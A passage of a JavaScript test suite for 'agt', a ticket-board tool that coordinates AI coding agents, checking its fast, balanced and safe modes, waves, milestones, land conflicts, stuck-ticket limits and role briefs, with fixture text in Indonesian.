  const after1 = todo(r, 'Sesudah gagal', ['--milestone', m1, '--blocked-by', bad]);
  for (let i = 0; i < 2; i++) assert.doesNotMatch(fastWork(r, bad, 'w1', { text: `BROKEN ${i}`, file: 'app.txt' }), /THREE TIMES/);
  assert.doesNotMatch(r.k('next').out, /STUCK/);
  assert.match(fastWork(r, bad, 'w1', { text: 'BROKEN 3', file: 'app.txt' }), /SAME FAILURE THREE TIMES[\s\S]*NOT-DONE/);
  const n = r.k('next').out;
  assert.match(n, /STUCK .*agt stop .*no new worker/);
  r.k('stop', bad, '--stopped', 'tes layar merah');
  assert.match(r.k('next').out, new RegExp(`OWNER ${bad} stopped[\\s\\S]*go on without it[\\s\\S]*START ${ok}`));
  fastLand(r, ok, 'w2');
  assert.match(r.k('next').out, new RegExp(`^SWEEP ${m1}`, 'm'));
  wave(r, m1, 'swept');
  wave(r, m1, 'tried', 'Baik jalan');
  const closed = r.k('milestone', 'wave', m1, 'closed').out;
  assert.match(closed, /IN-MAIN \S+ Baik\n/);
  assert.match(closed, new RegExp(`NOT-DONE ${bad} Gagal: tes layar merah`));
  assert.match(closed, new RegExp(`NOT-DONE ${after1} Sesudah gagal: waits for ${bad}`));
  assert.match(fs.readFileSync(path.join(r.dir, '.agent-tickets', 'log', 'board.jsonl'), 'utf8'), /gate-passed.*"wave":true/);
  const next = todo(r, 'Berikut');
  assert.notEqual(msOf(r, next), m1);
  assert.match(r.k('next').out, new RegExp(`^START ${next}$`, 'm'));
  // the owner may still bring it back, and what waited for it follows
  r.k('owner', bad, 'retry-new', '--words', 'coba lagi');
  assert.match(r.k('next').out, new RegExp(`^WORK ${bad} new`, 'm'));
  assert.match(r.k('brief', bad, '--role', 'worker', W).out, /The ticket had stopped, and the owner decided/);
  const late = fastLand(r, bad, 'w3', { file: 'app.txt', text: 'baik\n' + '// ' + 'Assumption ABC235: baik saja\n' });
  assert.match(late, /ASSUMPTION ABC235 .*report of the wave/); // the next one, where it now is
  assert.equal(msOf(r, bad), msOf(r, next));
  assert.equal(msOf(r, after1), msOf(r, next));
  assert.doesNotMatch(late, /WAVE-LANDED|GATE/);
  assert.match(r.k('next').out, new RegExp(`^START ${after1}$`, 'm'));
});

test('MODE-13 fast: a wave of which nothing landed is only reported; different failures are not the same one', () => {
  const r = pure(repo({ mode: 'fast' }));
  const id = todo(r, 'A');
  const m1 = msOf(r, id);
  const named = (name) => `node -e "console.log('not ok 1 - ${name}');process.exit(1)"`;
  for (const x of ['satu', 'dua', 'tiga']) assert.doesNotMatch(fastWork(r, id, 'w1', { tests: named(x), text: x }), /THREE TIMES|PASSED/);
  assert.doesNotMatch(r.k('next').out, /STUCK/);
  r.k('stop', id, '--stopped', 'buntu');
  const n = r.k('next').out;
  assert.match(n, new RegExp(`^REPORT ${m1}`, 'm'));
  assert.doesNotMatch(n, /SWEEP|TRY|FULLTESTS/);
  assert.match(r.k('milestone', 'wave', m1, 'closed').out, /NOT-DONE \S+ A: buntu[\s\S]*nothing landed/);
  // backlog with nothing fit: said once, asked again when a ticket is added
  r.k('new', 'Nanti', AN);
  assert.match(r.k('next').out, /NEXT-WAVE none yet/);
  wave(r, 'none', 'planned');
  assert.doesNotMatch(r.k('next').out, /NEXT-WAVE/);
  r.k('new', 'Baru', AN);
  assert.match(r.k('next').out, /NEXT-WAVE none yet/);
});

test('MODE-1/3/7: the mode changes with tickets in flight; each keeps the way it was sealed under', () => {
  const r = repo({ mode: 'balanced', max_parallel: 9, sensitive_paths: ['uang.txt'] });
  const f = path.join(r.dir, '.agent-tickets', 'settings.json');
  const mode = (m) => fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(fs.readFileSync(f, 'utf8')), mode: m }));
  const lines = ['--done-when', '- [ ] uang benar', '--out-of-scope', 'lain'];
  const dod = (id, w, risk) => { r.k('agent', id, 'worker', w); return r.k('propose', id, ...lines, '--risk', risk, { role: 'worker', agent: w }).out; };
  const none = todo(r, 'Tanpa risiko');
  const ms = msOf(r, none);
  const [risky, back, fresh] = ['Berisiko', 'Dikembalikan', 'Belum'].map((x) => todo(r, x, ['--milestone', ms]));
  assert.match(dod(none, 'w1', 'none'), /SEALED/);
  assert.match(dod(risky, 'w2', 'money'), /PROPOSED/);
  assert.match(dod(back, 'w3', 'money'), /PROPOSED/);
  r.k('agent', back, 'reviewer', 'r3');
  r.k('dod-verdict', back, 'return', '--note', 'kosong', { role: 'reviewer', agent: 'r3' });
  const seal = r.k('show', none, '--state').out.match(/SEAL (\S+) intact/)[1];
  mode('fast');
  let n = r.k('next').out;
  assert.match(n, new RegExp(`REVIEW ${risky} dod new`));
  assert.match(n, new RegExp(`DOD ${back} resume w3`));
  assert.match(n, new RegExp(`SEAL ${fresh}: agt propose ${fresh} `));
  assert.match(n, new RegExp(`START ${none}`));
  // the returned one goes on under full review, with the text that belongs to it
  const w3 = { role: 'worker', agent: 'w3' };
  const b = r.k('brief', back, '--role', 'worker', w3).out;
  assert.match(b, /DoD stage \(ticket in todo\)/);
  assert.doesNotMatch(b, /Fast mode|--risk/);
  assert.match(r.k('propose', back, ...lines, w3).out, /PROPOSED/);
  assert.match(r.k('brief', fresh, '--role', 'worker', W).out, /in todo \(unsealed\), not sealed yet: the foreman seals it/);
  assert.match(r.k('propose', fresh).out, /SEALED[\s\S]*READY \S+: the foreman starts it/);
  // sealed under balanced: same seal, still reviewed, sensitive paths still count
  assert.match(r.k('show', none, '--state').out, new RegExp(`REVIEWER yes  MODE balanced[\\s\\S]*SEAL ${seal} intact`));
  assert.match(fastWork(r, none, 'w1', { file: 'uang.txt' }), /touches sensitive paths/);
  r.k('redproof', none, 'dirusak, merah', W);
  assert.match(r.k('submit', none, W).out, /REVIEW \S+: waits for its reviewer/);
  // sealed under fast, landed on a balanced and a safe board: still no reviewer
  r.k('start', fresh);
  mode('safe');
  r.k('agent', fresh, 'worker', 'w4');
  assert.match(r.k('brief', fresh, '--role', 'worker', { role: 'worker', agent: 'w4' }).out, /Fast mode: make the main path work/);
  assert.match(fastWork(r, fresh, 'w4', { file: 'uang.txt' }), /PASSED \S+: its tests are green/);
  assert.match(r.k('land').out, /LANDED/);
  assert.match(r.k('milestone', 'wave', ms, 'swept').out, /only in fast mode/);
  const plain = todo(r, 'Aman');
  assert.match(r.k('next').out, new RegExp(`DOD ${plain}`));
});

test('MODE-3/14: a milestone worked under another mode keeps its gate on a fast board; a closed wave opens none on a balanced one', () => {
  const r = repo();
  const f = path.join(r.dir, '.agent-tickets', 'settings.json');
  const mode = (m) => fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(fs.readFileSync(f, 'utf8')), mode: m }));
  const old = todo(r, 'Lama');
  const m0 = msOf(r, old);
  passed(r, old);
  mode('fast');
  assert.match(r.k('land').out, new RegExp(`GATE ${m0}`));
  assert.match(r.k('questions').out, new RegExp(`${m0}: `));
  const id = todo(r, 'Baru');
  const m1 = msOf(r, id);
  assert.match(r.k('next').out, new RegExp(`START ${id}[\\s\\S]*GATE ${m0}`));
  fastLand(r, id, 'w5');
  wave(r, m1, 'swept');
  r.k('fulltest', m1);
  wave(r, m1, 'tried', 'jalan');
  r.k('milestone', 'wave', m1, 'closed');
  mode('balanced');
  const n = r.k('next').out;
  assert.match(n, new RegExp(`GATE ${m0}`));
  assert.doesNotMatch(n, new RegExp(m1));
  assert.match(r.k('status').out, new RegExp(`${m1} reached wave-closed`));
});

test('MODE-7 fast: an amend opens the seal; submit takes it again in work, the foreman in todo', () => {
  const r = pure(repo({ mode: 'fast' }));
  const id = todo(r, 'A');
  assert.match(r.k('amend', id, '--words', 'ubah').out, /agt propose .*agt next: SEAL/);
  assert.match(r.k('next').out, new RegExp(`SEAL ${id}: amended by the owner`));
  assert.equal(r.k('write', id, 'Request', 'Baru.', AN).code, 0);
  assert.match(r.k('propose', id).out, /READY/);
  r.k('start', id);
  r.k('agent', id, 'worker', 'w1');
  assert.match(r.k('amend', id, '--words', 'ubah lagi').out, /taken again at submit/);
  assert.match(r.k('next').out, new RegExp(`^WORK ${id} resume w1 amended by the owner$`, 'm'));
  r.k('agent', id, 'worker', 'w1');
  const b = r.k('brief', id, '--role', 'worker', W).out;
  assert.match(b, /Amended by the owner/);
  assert.doesNotMatch(b, STALE);
  fastLand(r, id, 'w1');
  // landed work amended: sealed again, built in a new worktree
  assert.match(r.k('amend', id, '--words', 'tambah').out, /REOPENED/);
  assert.match(r.k('next').out, new RegExp(`SEAL ${id}`));
  assert.match(r.k('propose', id).out, /READY/);
  assert.match(r.k('next').out, new RegExp(`^START ${id}$`, 'm'));
});


test('MODE-8 fast: land sending a ticket back three times stops it; the wave goes on, and the owner\'s choice counts anew', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '', fast_test_command: 'test -f .env', worktree_setup: '' }));
  fs.writeFileSync(path.join(r.dir, '.gitignore'), '.env\n');
  r.git('add', '.gitignore');
  r.git('commit', '-qm', 'ignore');
  const id = todo(r, 'A');
  const m1 = msOf(r, id);
  r.k('start', id);
  fs.writeFileSync(path.join(wtOf(r, id), '.env'), ''); // only the worker's tree has it: green there, red at land
  const round = (n) => {
    commit(r.dir, 'main.txt', `${n}\n`); // main moves, so the tests are not carried
    assert.match(fastWork(r, id, 'w1', { text: `${n}\n` }), /PASSED/);
    assert.match(r.k('land').out, /BACK \S+: the tests are red/);
    return r.k('next').out;
  };
  assert.match(round(1), new RegExp(`^WORK ${id} resume w1`, 'm'));
  assert.match(round(2), new RegExp(`^WORK ${id} resume w1`, 'm'));
  const n = round(3);
  assert.match(n, new RegExp(`^STUCK ${id} worker w1: red at land three times; do not resume it: agt stop`, 'm'));
  assert.doesNotMatch(n, /^WORK/m);
  r.k('stop', id, '--stopped', 'merah di land');
  assert.match(r.k('next').out, new RegExp(`^REPORT ${m1}`, 'm'));
  r.k('owner', id, 'retry-same', '--words', 'coba');
  assert.match(r.k('next').out, new RegExp(`^WORK ${id} resume w1`, 'm'));
});

test('MODE-8 fast: conflicts alone stop a ticket only at the sixth', () => {
  const r = pure(repo({ mode: 'fast' }));
  const id = todo(r, 'A');
  r.k('start', id);
  r.k('agent', id, 'worker', 'w1');
  const back = (n) => fs.appendFileSync(path.join(r.dir, '.agent-tickets/log', `${id}.jsonl`), `${JSON.stringify({ t: `2040-01-01 00:00:0${n}`, event: 'land-back', why: 'conflict', kind: 'conflict', conflict: true, files: ['a.txt'] })}\n`);
  for (let n = 1; n <= 5; n++) back(n);
  assert.match(r.k('next').out, new RegExp(`^WORK ${id} resume w1`, 'm'));
  back(6);
  assert.match(r.k('next').out, new RegExp(`^STUCK ${id} worker w1: sent back by land six times`, 'm'));
});

test('MODE-8 fast: six failed hand-overs in a row stop a ticket whatever fails', () => {
  const r = pure(repo({ mode: 'fast' }));
  const id = todo(r, 'A');
  const fail = (n) => fastWork(r, id, 'w1', { text: `${n}`, tests: `node -e "console.log('not ok 1 - t${n % 2}');process.exit(1)"` });
  for (let n = 1; n <= 5; n++) assert.doesNotMatch(fail(n), /stop here/);
  assert.doesNotMatch(r.k('next').out, /STUCK/);
  assert.match(fail(6), /SIX FAILED HAND-OVERS[\s\S]*NOT-DONE/);
  assert.match(r.k('next').out, /STUCK \S+ worker w1: six failed hand-overs in a row/);
});

test('MODE-12 fast: the latest full run counts', () => {
  const flag = path.join(tmpdir('agt-flag-'), 'ok');
  const r = pure(repo({ mode: 'fast', full_test_command: `test -f ${flag}` }));
  const id = todo(r, 'A');
  const m = msOf(r, id);
  fastLand(r, id, 'w1');
  wave(r, m, 'swept');
  r.k('fulltest', m);
  assert.match(r.k('next').out, /TRY \S+: full tests failed/);
  fs.writeFileSync(flag, '');
  r.k('fulltest', m);
  assert.match(r.k('next').out, /TRY \S+: full tests green/);
  wave(r, m, 'tried', 'jalan');
  assert.match(r.k('milestone', 'wave', m, 'closed').out, /FULLTESTS full tests green/);
});

test('MODE-13 fast: a ticket revived after its wave was closed goes, with what waited for it, into the next one and is swept there', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  const a = todo(r, 'A');
  const m1 = msOf(r, a);
  const b = todo(r, 'B', ['--milestone', m1, '--blocked-by', a]);
  r.k('start', a);
  r.k('agent', a, 'worker', 'w1');
  r.k('stop', a, '--stopped', 'buntu');
  r.k('milestone', 'wave', m1, 'closed');
  assert.match(r.k('owner', a, 'retry-new', '--words', 'lagi').out, /NEXT-WAVE-TICKET/);
  const m2 = msOf(r, a);
  assert.notEqual(m2, m1);
  // the wave it came into is still the analyst's to fill
  const c1 = idOf(r.k('new', 'C', '--request', 'C jalan.', AN).out);
  assert.match(r.k('next').out, new RegExp(`^NEXT-WAVE ${m2}`, 'm'));
  r.k('move', c1, 'todo', '--milestone', 'next', AN);
  assert.equal(msOf(r, c1), m2);
  wave(r, m2, 'planned');
  fastLand(r, a, 'w2');
  fastLand(r, c1, 'w3');
  assert.equal(msOf(r, b), m2);
  // B may go on now: the sweep waits for it
  let n = r.k('next').out;
  assert.match(n, new RegExp(`^START ${b}$`, 'm'));
  assert.doesNotMatch(n, /SWEEP/);
  fastLand(r, b, 'w4');
  n = r.k('next').out;
  assert.match(n, new RegExp(`^SWEEP ${m2}: 3 ticket`, 'm'));
  assert.match(closeWave(r, m2), new RegExp(`IN-MAIN ${a} A`));
});

test('MODE-8 fast: of tickets in conflict over one file the first sent back lands first; the others are held, never for good', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '', max_parallel: 5 }));
  const [a, b, d] = ['A', 'B', 'D'].map((x, i) => todo(r, x, i ? ['--milestone', 'current'] : []));
  for (const x of [a, b, d]) r.k('start', x);
  const w = { [a]: 'w1', [b]: 'w2', [d]: 'w3' };
  for (const x of [a, b, d]) fastWork(r, x, w[x], { file: 'app.txt', text: `${x}\ntwo\nthree\n` });
  assert.match(r.k('land').out, /LANDED/);
  assert.match(r.k('land').out, new RegExp(`BACK ${b} conflict`));
  assert.match(r.k('land').out, new RegExp(`BACK ${d} conflict`));
  let n = r.k('next').out;
  assert.match(n, new RegExp(`^WORK ${b} resume w2`, 'm'));
  assert.match(n, new RegExp(`^HELD ${d}: ${b} was sent back over the same file \\(app.txt\\)`, 'm'));
  assert.doesNotMatch(n, new RegExp(`WORK ${d}`));
  // the first one stops: the second goes on
  r.k('stop', b, '--stopped', 'buntu');
  n = r.k('next').out;
  assert.match(n, new RegExp(`^WORK ${d} resume w3`, 'm'));
  assert.doesNotMatch(n, /HELD/);
  // revived, it is first again while the other is not at work
  r.k('owner', b, 'retry-same', '--words', 'lagi');
  assert.match(r.k('next').out, new RegExp(`^WORK ${b} resume w2`, 'm'));
  sh(wtOf(r, b), 'git', ['merge', '-q', 'main']);
  assert.match(fastWork(r, b, 'w2', { file: 'app.txt', text: `${a} ${b}\ntwo\nthree\n` }), /PASSED/);
  n = r.k('next').out;
  assert.match(n, new RegExp(`^LAND ${b}`, 'm'));
  assert.match(n, /^HELD/m);
  assert.match(r.k('land').out, /LANDED/);
  assert.match(r.k('next').out, new RegExp(`^WORK ${d} resume w3`, 'm'));
});

test('LBL-26: TechDebt Shortcut release is a debt due before release in every mode, at no milestone; a wave names how many and the new ones', () => {
  for (const mode of ['balanced', 'safe', 'fast']) {
    const r = repo({ mode });
    commit(r.dir, 'lama.js', c('TechDebt Shortcut release: kuitansi belum ada') + '\n' + c('TechDebt Shortcut rilis: salah kata') + '\n');
    const o = r.k('labels').out;
    assert.match(o, /^RELEASE-DEBT lama\.js:1 TechDebt Shortcut release: kuitansi belum ada$/m);
    assert.match(o, /MALFORMED lama\.js:2/);
    assert.doesNotMatch(o, /^DUE /m);
    assert.match(r.k('labels', '--due', 'release').out, /RELEASE-DEBT/);
    assert.doesNotMatch(r.k('labels', '--due', 'MS-261213120001').out, /RELEASE-DEBT/);
  }
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  commit(r.dir, 'lama.js', c('TechDebt Shortcut release: kuitansi belum ada') + '\n');
  const id = todo(r, 'A');
  fastLand(r, id, 'w1', { file: 'bayar.js', text: c('TechDebt Shortcut release: bayar ganda belum dicegah') + '\n' });
  assert.match(closeWave(r, msOf(r, id)), /RELEASE-DEBT 2 in the code, 1 new in this wave\nNEW-DEBT bayar\.js: TechDebt Shortcut release: bayar ganda/);
});

test('AGT-10: blocked_by refuses a circle in every mode', () => {
  for (const mode of ['balanced', 'fast']) {
    const r = repo({ mode });
    const [a, b, d] = ['A', 'B', 'D'].map((x) => todo(r, x));
    assert.equal(r.k('set', b, `blocked_by=${a}`, AN).code, 0);
    assert.equal(r.k('set', d, `blocked_by=${b}`, AN).code, 0);
    const o = r.k('set', a, `blocked_by=${d}`, AN);
    assert.equal(o.code, 1);
    assert.match(o.out, new RegExp(`${a} waits for ${d} waits for ${b} waits for ${a}`));
    assert.match(fs.readFileSync(ticketFile(r, a), 'utf8'), /blocked_by: \[\]/);
  }
});

test('MODE-11/12 fast: a plan ends with the tickets it chose; the briefs of a wave take its id, and the try names what the next wave holds', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  const mk = (x) => idOf(r.k('new', x, '--request', `${x} jalan.`, AN).out);
  const [a, b, d] = ['A', 'B', 'D'].map(mk);
  r.k('move', a, 'todo', '--milestone', 'next', AN);
  const m = msOf(r, a);
  wave(r, m, 'planned');
  r.k('cancel', a, '--words', 'batal');
  r.k('move', b, 'todo', '--milestone', 'next', AN);
  assert.equal(msOf(r, b), m); // the empty milestone is used again
  let n = r.k('next').out;
  assert.match(n, new RegExp(`^NEXT-WAVE ${m}`, 'm'));
  assert.doesNotMatch(n, /START/);
  assert.match(r.k('brief', m, '--role', 'analyst', '--job', 'wave', AN).out, /## Choosing the wave[\s\S]*same business rule/);
  wave(r, m, 'planned');
  fastLand(r, b, 'w1');
  assert.match(r.k('brief', '--role', 'analyst', '--job', 'sweep', m, AN).out, /ASSUMED <the choice/);
  wave(r, m, 'swept');
  assert.match(r.k('brief', '--role', 'analyst', '--job', 'try', m, AN).out, /Already in the next wave: nothing/);
  const bug = idOf(r.k('new', 'Layar kosong', '--type', 'bug', '--request', 'Tampil.', '--repro', '1. buka', '--todo', '--milestone', 'next', AN).out);
  assert.match(r.k('brief', '--role', 'analyst', '--job', 'try', m, AN).out, new RegExp(`Already in the next wave: ${bug} Layar kosong[\\s\\S]*never the shared`));
  assert.match(r.k('brief', '--role', 'analyst', '--job', 'try', msOf(r, bug), AN).out, new RegExp(`the open wave is ${m}, not`));
  assert.ok(d);
});

test('MODE-6 fast: agt help says only what holds there, and a brief leaves out empty sections; elsewhere help is whole', () => {
  const r = pure(repo({ mode: 'fast' }));
  for (const x of ['new', 'move', 'set', 'submit', 'milestone']) assert.doesNotMatch(r.k('help', x).out, /--light|the owner|MIL-|red-proof/);
  const id = todo(r, 'A');
  r.k('start', id);
  r.k('agent', id, 'worker', 'w1');
  const b = r.k('brief', id, '--role', 'worker', W).out;
  assert.match(b, /## Request[\s\S]*## Done when[\s\S]*## Out of scope/);
  assert.doesNotMatch(b, /^## (Manual checks|Review|Questions|Handoff|Background)$/m);
  assert.match(b, /TechDebt Shortcut release: <what is wrong>[\s\S]*data of its own|data of its own[\s\S]*TechDebt Shortcut release: <what is wrong>/);
  assert.match(repo({ mode: 'balanced' }).k('help', 'new').out, /--light/);
});

test('MODE-6: the foreman reads the text of the board\'s mode, is told when the mode changed, and old work brings its own part', () => {
  const r = repo({ mode: 'balanced', max_parallel: 9 });
  const f = path.join(r.dir, '.agent-tickets', 'settings.json');
  const mode = (m) => fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(fs.readFileSync(f, 'utf8')), mode: m }));
  const brief = (env = {}) => r.k('brief', '--role', 'foreman', { env }).out;
  assert.doesNotMatch(r.k('next').out, /BRIEF|MODE-CHANGED/); // nothing new to say outside fast mode
  for (const m of ['balanced', 'safe']) {
    mode(m);
    const b = brief();
    assert.match(b, new RegExp(`foreman — ${m} mode[\\s\\S]*## The loop[\\s\\S]*\`DOD <id> <how>\`[\\s\\S]*## Milestone gate and full tests[\\s\\S]*## Never`));
    assert.doesNotMatch(b, /\bwaves?\b|SWEEP|NEXT-WAVE|`TRY|`SEAL|agt milestone wave|fast mode|Begun under/i);
    assert.doesNotMatch(r.k('next').out, /BRIEF|MODE-CHANGED/);
  }
  const id = todo(r, 'Lama');
  r.k('agent', id, 'worker', 'w1');
  r.k('propose', id, '--done-when', '- [ ] a', '--out-of-scope', 'b', W);
  mode('fast');
  assert.match(r.k('next').out, /^MODE-CHANGED from safe to fast: run agt brief --role foreman now/);
  const start = () => sh(r.dir, AGT, ['session-start'], { input: JSON.stringify({ cwd: r.dir, session_id: 's9', source: 'compact' }) }).out;
  assert.match(start(), /First run `agt brief --role foreman`[\s\S]*MODE-CHANGED/);
  let b = brief({ CLAUDE_CODE_SESSION_ID: 's1' });
  assert.match(b, new RegExp(`Begun under another mode: ${id}[\\s\\S]*## Tickets that began before[\\s\\S]*REVIEW <id>[\\s\\S]*## Milestones that were worked before[\\s\\S]*GATE <ms>`));
  assert.doesNotMatch(r.k('next').out, /MODE-CHANGED/);
  assert.match(r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 's2' } }).out, /^BRIEF: this session has not read/);
  assert.doesNotMatch(r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 's1' } }).out, /BRIEF/);
  r.k('cancel', id, '--words', 'x');
  b = brief();
  assert.match(b, /foreman — fast mode[\s\S]*## The loop[\s\S]*NEXT-WAVE[\s\S]*## Never/);
  assert.doesNotMatch(b, STALE);
  noVar(b);
  todo(r, 'Baru');
  assert.doesNotMatch(start(), STALE);
  assert.equal(r.k('brief', '--role', 'foreman', W).code, 6);
});

test('MODE-6 fast: what does not exist there is refused in its own words: a review, a split, a prerequisite, a question on a ticket', () => {
  const r = repo({ mode: 'fast' });
  const id = todo(r, 'A');
  r.k('start', id);
  r.k('agent', id, 'worker', 'w1');
  const no = (re, ...a) => { const o = r.k(...a); assert.notEqual(o.code, 0, o.out); assert.match(o.out, re); assert.doesNotMatch(o.out, STALE); };
  no(/nobody reviews it, its test decides/, 'brief', id, '--role', 'reviewer', R);
  no(/nobody reviews it/, 'agent', id, 'reviewer', 'r1');
  no(/nobody reviews it/, 'verdict', id, 'pass', '--note', 'x', R);
  no(/nobody reviews it/, 'dod-verdict', id, 'agree', '--note', 'x', R);
  no(/there is no split job/, 'brief', id, '--role', 'analyst', '--job', 'split', AN);
  no(/there is no prerequisite job/, 'brief', '--role', 'analyst', '--job', 'prerequisite', AN);
  no(/is not split/, 'split', id, 'B', 'Dua.', AN);
  no(/build what is missing inside it/, 'stop', id, '--prerequisite', 'x', '--at', 'a:1', W);
  no(/needs none/, 'redproof', id, 'x', W);
  no(/waits for no answer/, 'question', 'new', 'Boleh?', '--ticket', id);
  no(/sealed already|contract is sealed/, 'propose', id, W);
  no(/only into a wave/, 'new', 'B', '--todo', '--request', 'x', AN);
  const g = (tool_input, tool_name = 'Edit') => sh(r.dir, AGT, ['guard'], { input: JSON.stringify({ cwd: r.dir, agent_id: 'w1', agent_type: 'agent-tickets:worker', tool_name, tool_input }) }).out;
  for (const o of [g({ file_path: ticketFile(r, id) }), g({ file_path: path.join(r.dir, 'app.txt') }), g({ command: 'git push' }, 'Bash')]) {
    assert.match(o, /deny/);
    assert.doesNotMatch(o, STALE);
    assert.doesNotMatch(o, NO_ASK);
  }
});

test('MODE-3 fast: a stop or a DoD stage from before the mode changed holds nothing; a split asked for a ticket under full review is still done', () => {
  const r = repo({ mode: 'balanced', max_parallel: 9 });
  const f = path.join(r.dir, '.agent-tickets', 'settings.json');
  const a = todo(r, 'A');
  const b = todo(r, 'B', ['--same-as', a]);
  const c1 = todo(r, 'C', ['--same-as', a]);
  r.k('agent', a, 'worker', 'w1');
  r.k('stop', a, '--prerequisite', 'x', '--at', 'app.txt:1', W);
  const w2 = { role: 'worker', agent: 'w2' };
  r.k('agent', b, 'worker', 'w2');
  const w3 = { role: 'worker', agent: 'w3' };
  r.k('agent', c1, 'worker', 'w3');
  r.k('propose', c1, '--done-when', '- [ ] a', '--out-of-scope', 'b', '--risk', 'money', w3);
  r.k('agent', c1, 'reviewer', 'r1');
  r.k('dod-verdict', c1, 'return', '--note', 'too big: dua hal', R);
  r.k('stop', c1, '--split', 'dua hal', w3);
  fs.writeFileSync(f, JSON.stringify({ ...JSON.parse(fs.readFileSync(f, 'utf8')), mode: 'fast' }));
  // w2 was writing a DoD when the mode changed: it may end, and is not waited for
  assert.equal(r.k('subagent-stop', { input: JSON.stringify({ cwd: r.dir, agent_type: 'agent-tickets:worker', agent_id: 'w2' }) }).out.trim(), '');
  const n = r.k('next').out;
  assert.match(n, new RegExp(`SEAL ${a}`));
  assert.match(n, new RegExp(`SEAL ${b}`));
  assert.match(n, new RegExp(`SPLIT ${c1}: dua hal`));
  assert.match(r.k('propose', a).out, /READY/);
  assert.match(r.k('brief', c1, '--role', 'analyst', '--job', 'split', AN).out, /Split a ticket that began under another mode/);
  assert.match(r.k('split', c1, 'C2', 'Dua jalan.', AN).out, /SEALED[\s\S]*SPLIT/);
});

test('MODE-6 fast: no brief agt can print there holds the old words; the wave jobs exist nowhere else', async () => {
  const { briefCombos, fastTags, roleText } = await import('../core/cmd-brief.mjs');
  const vars = { id: 'X', language: 'L', root: '/r', wt: '/w', milestone: 'MS-1', since: 'abc' };
  for (const [role, stage, mode, tags, fast] of briefCombos().filter((x) => x[4])) {
    const text = `${roleText(role, tags, vars)}\n${roleText('../modes/fast', fastTags(role, stage, mode), vars)}`;
    if (role === 'worker') assert.doesNotMatch(text, NO_ASK);
    // Printed only while work begun under another mode is still there (MODE-3).
    const old = /^old-/.test(stage) ? roleText('../modes/fast', [`foreman:${stage}`], vars) : stage === 'split' ? roleText('../modes/fast', ['analyst:split'], vars) : '';
    assert.doesNotMatch(text.replace(old, ''), STALE, `${role} ${stage} ${mode}`);
    noVar(text);
  }
  const r = repo({ mode: 'balanced' });
  assert.equal(r.k('brief', '--role', 'analyst', '--job', 'wave', AN).code, 1);
  assert.match(r.k('milestone', 'wave', 'none', 'planned', AN).out, /only in fast mode/);
});

test('LIFE-T17/T19: pass then land; the board goes into the land commit; land follows the queue', () => {
  const r = repo();
  const a = todo(r, 'A');
  const b = todo(r, 'B', ['--milestone', 'current']);
  passed(r, a);
  passed(r, b, { file: 'other.txt', text: 'x\n' });
  assert.match(r.k('next').out, new RegExp(`LAND ${a} \\(then ${b}\\)`));
  assert.equal(r.k('land', b).code, 5);
  let o = r.k('land');
  assert.match(o.out, new RegExp(`LANDED ${a} at [0-9a-f]+ \\(1 files; tests carried`));
  assert.equal(phase(r, a), 'done done');
  assert.ok(!fs.existsSync(wtOf(r, a)));
  assert.equal(r.git('branch', '--list', `agt/${a}`).out.trim(), '');
  assert.equal(r.git('status', '--porcelain').out.trim(), '');
  assert.match(r.git('show', '--stat', '--format=%s', '-m', '--first-parent', 'HEAD').out, /agt land [\s\S]*\.agent-tickets\/(\{review => )?done/);
  // b now lands on top of a: main moved, so the merged content is tested again
  o = r.k('land', b);
  assert.match(o.out, /LANDED[\s\S]*specific green, fast green[\s\S]*MILESTONE-REACHED/);
});

test('LIFE-T18: a light ticket passes on its tests without a reviewer and lands', () => {
  const r = repo();
  const id = todo(r, 'Ganti teks', ['--light']);
  const wt = started(r, id, { light: true });
  commit(wt, 'app.txt', 'satu\n');
  r.k('write', id, 'Handoff', 'teks', W);
  const o = r.k('submit', id, '--tests', 'none', W);
  assert.match(o.out, /PASSED \S+: no reviewer, its tests decide/);
  assert.equal(phase(r, id), 'review passed');
  assert.match(r.k('land').out, /LANDED/);
});

// ----- LIFE-T20, LIFE-T21 -----

test('LIFE-T20: a land conflict or red tests send the ticket back to the same worker', () => {
  const r = repo();
  const a = todo(r, 'A');
  const b = todo(r, 'B', ['--milestone', 'current']);
  passed(r, a, { text: 'one\nAAA\n' });
  const wtb = passed(r, b, { text: 'one\nBBB\n' });
  assert.match(r.k('land').out, /LANDED/);
  let o = r.k('land');
  assert.equal(o.code, 3);
  assert.match(o.out, new RegExp(`BACK ${b} conflict with main in app.txt: its worker w1 merges main`));
  assert.equal(phase(r, b), 'in_progress land-back');
  assert.match(r.k('next').out, new RegExp(`WORK ${b} resume w1 land sent it back`));
  const home = path.join(CLAUDE, 'projects', '-x-fore');
  fs.mkdirSync(home, { recursive: true });
  const over = (n) => {
    fs.writeFileSync(path.join(home, 'sess-home-2.jsonl'), JSON.stringify({ type: 'assistant', message: { role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: n, output_tokens: 1 } } }) + '\n');
    return r.k('next', { env: { CLAUDE_CODE_SESSION_ID: 'sess-home-2' } }).out;
  };
  assert.match(over(160000), new RegExp(`^WORK ${b} .*land sent it back`, 'm'));
  assert.doesNotMatch(over(260000), /^WORK /m);
  // the worker merges main itself, resolves, and submits again: a new review round
  sh(wtb, 'git', ['merge', 'main']);
  commit(wtb, 'app.txt', 'one\nAAA\nBBB\n');
  assert.match(r.k('submit', b, W).out, /REVIEW/);
  assert.match(r.k('next').out, new RegExp(`REVIEW ${b} land-back round 2 since [0-9a-f]{7}: judge only the merge since then resume r1`));
  assert.equal(phase(r, b), 'review land-back-review');
  assert.match(over(160000), new RegExp(`^REVIEW ${b} land-back `, 'm'));
  assert.doesNotMatch(over(260000), /^REVIEW /m);
  r.k('verdict', b, 'pass', '--note', 'ok', R);
  assert.match(r.k('land').out, /LANDED/);
  assert.doesNotMatch(r.k('next').out, /land-back/);
  // red on the merged content
  const c = todo(r, 'C');
  const d = todo(r, 'D', ['--milestone', 'current']);
  passed(r, c, { file: 'c.txt', text: 'c\n' });
  passed(r, d, { file: 'd.txt', text: 'd\n' });
